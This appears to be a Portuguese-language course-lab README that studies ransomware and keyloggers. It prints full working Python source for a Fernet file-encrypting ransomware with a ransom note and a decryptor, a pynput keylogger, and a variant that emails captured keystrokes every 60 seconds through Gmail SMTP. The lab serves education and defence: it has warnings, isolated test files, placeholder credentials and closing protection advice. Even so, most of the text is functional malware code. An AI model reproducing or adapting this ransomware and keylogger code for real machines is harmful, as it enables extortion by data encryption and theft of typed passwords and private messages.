# Lab: Análise de Ransomware e Keylogger (simulação educacional)

Projeto de estudo que fiz no curso de segurança da **DIO**. A proposta foi entender, na prática e em ambiente controlado, como duas ameaças clássicas funcionam por dentro: **ransomware** (sequestro de dados por criptografia) e **keylogger** (captura do que é digitado). O objetivo aqui não é atacar nada. É aprender como esses ataques agem justamente pra saber detectar, mitigar e defender.

> ### Aviso importante
> Todo o conteúdo deste repositório é **educacional** e foi executado em **ambiente isolado e controlado**, sobre arquivos de teste criados só pra isso.
> - Não existe payload real, servidor de comando (C2), alvo externo, nem qualquer link que infecte alguém.
> - Os exemplos usam dados fictícios, só para ilustrar a atividade. Credencial de verdade jamais deve entrar em código, ainda mais público.
> - Rodar código desse tipo fora de um laboratório isolado é irresponsável e pode ser crime. Não faça isso.

![Simulação de criptografia executada no Colab](IMAGES/01-criptografia.png)

## Objetivo do estudo

Reproduzir e documentar, passo a passo, os exemplos apresentados no curso, pra fixar como cada ameaça opera por dentro. No final eu reúno as boas práticas de proteção que tirei do exercício, que no fundo é o que interessa: usar o conhecimento ofensivo pra melhorar a defesa.

## Ambiente

- Linguagem: **Python 3**
- Bibliotecas: `cryptography` (Fernet) e `pynput`
- Execução: máquina isolada, sobre uma pasta `test_files/` com arquivos descartáveis criados só pro teste

---

## Como rodar

Faça isso só em máquina ou ambiente isolado. Salve os códigos das partes 1 e 2 como `ransomware.py` e `descriptografar.py` em uma pasta nova, com um subdiretório `test_files/` contendo apenas arquivos descartáveis.

```console
$ pip install cryptography
$ python3 ransomware.py
Simulacao executada! Arquivos criptografados.
$ python3 descriptografar.py
Arquivos restaurados com sucesso
```

---

## Parte 1: Ransomware, criptografando os dados

```python
from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem_resgate():
    with open("LEIA_ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados (simulacao de aula)!\n")
        f.write("Este e apenas um exemplo educacional.\n")
        f.write("NUNCA execute scripts assim fora de ambiente seguro!\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Simulacao executada! Arquivos criptografados.")

if __name__ == "__main__":
    main()
```

**Como funciona:** primeiro eu gero uma chave de criptografia segura e salvo num arquivo pra usar depois. A função `encontrar_arquivos` varre a pasta de testes e junta tudo que vai ser cifrado, deixando de fora o próprio script e a chave pra não quebrar o processo. Cada arquivo é lido, criptografado com a chave (Fernet, que é simétrico) e reescrito já cifrado. No fim, uma mensagem de resgate educativa é criada, imitando o comportamento de um ransomware de verdade.

A execução termina com `Simulacao executada! Arquivos criptografados.`

---

## Parte 2: Ransomware, descriptografando os dados

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

**Como funciona:** aqui eu carrego a mesma chave gerada na Parte 1 e faço o caminho inverso. Uso a mesma lógica de busca pra achar os arquivos que tinham sido cifrados, leio o conteúdo criptografado e reverto ao original, reescrevendo cada arquivo. É o que, num caso real, só seria possível com a chave em mãos, e é exatamente por isso que backup importa tanto.

![Execução da descriptografia](IMAGES/02-descriptografia.png)

---

## Parte 3: Keylogger, capturando o teclado

```python
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

**Como funciona:** um keylogger simples que grava as teclas digitadas num arquivo `log.txt`. A função `on_press` escreve o caractere normal ou, se for uma tecla especial, uma representação em texto. As teclas do conjunto `IGNORAR` (Shift, Ctrl e afins) ficam de fora pra não poluir o registro.

![Criando o keylogger](IMAGES/03-keylogger.png)

---

## Parte 4: Keylogger enviando os dados por e-mail

```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""
EMAIL_ORIGEM = "SEU_EMAIL@gmail.com"       # placeholder, nunca use credencial real
EMAIL_DESTINO = "EMAIL_DESTINO@gmail.com"  # placeholder
SENHA_EMAIL = "SUA_SENHA_DE_APP"           # placeholder, jamais em codigo publico

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "dados capturados"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar:", e)
        log = ""
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"

listener = keyboard.Listener(on_press=on_press)
listener.start()

enviar_email()

listener.join()
```

**Como funciona:** a mesma captura da Parte 3, só que agora o conteúdo do `log` é enviado por e-mail a cada 60 segundos, via SMTP do Gmail, e o registro é limpo depois de cada envio. É esse envio para fora (a exfiltração) que caracteriza a parte mais perigosa de um keylogger real.

> **Sobre as credenciais:** o e-mail e a senha do código são marcadores fictícios. Credencial de verdade nunca deve ir para o código, muito menos em repositório público. Segurança começa por esse cuidado.

![Funcionamento por e-mail](IMAGES/04-keylogger-email.png)

---

## O que eu tiro disso: como se proteger

Estudar como o ataque funciona só vale a pena se vira defesa. As boas práticas que reforcei com esse lab:

- Mantenha um **antivírus** bom e atualizado, ele ajuda a barrar boa parte de vírus e malwares.
- Deixe o **firewall** ativo pra controlar o que entra e sai da máquina.
- Só rode programas e arquivos de origem confiável. Na dúvida, use um ambiente isolado (sandbox ou VM).
- Faça **backups** regulares dos arquivos importantes e guarde longe da máquina (HD externo, nuvem). Contra ransomware, backup é a melhor defesa.
- Desconfie de links e anexos estranhos. A maioria dos ataques começa por aí.
- Mantenha **sistema e programas atualizados**, pra fechar as falhas que os atacantes exploram.
- Use **senhas fortes e diferentes** por conta, e ative verificação em duas etapas onde der.

Segurança também depende do comportamento da gente. Entender o outro lado é o que ajuda a não cair.

## Sobre o projeto

Feito em novembro de 2025, no curso de segurança da DIO. Repositório de estudo, sem fins comerciais.

Em 2026 reorganizei o repositório, revisando os dados de exemplo e a documentação, com IA como ferramenta de apoio nessa revisão.
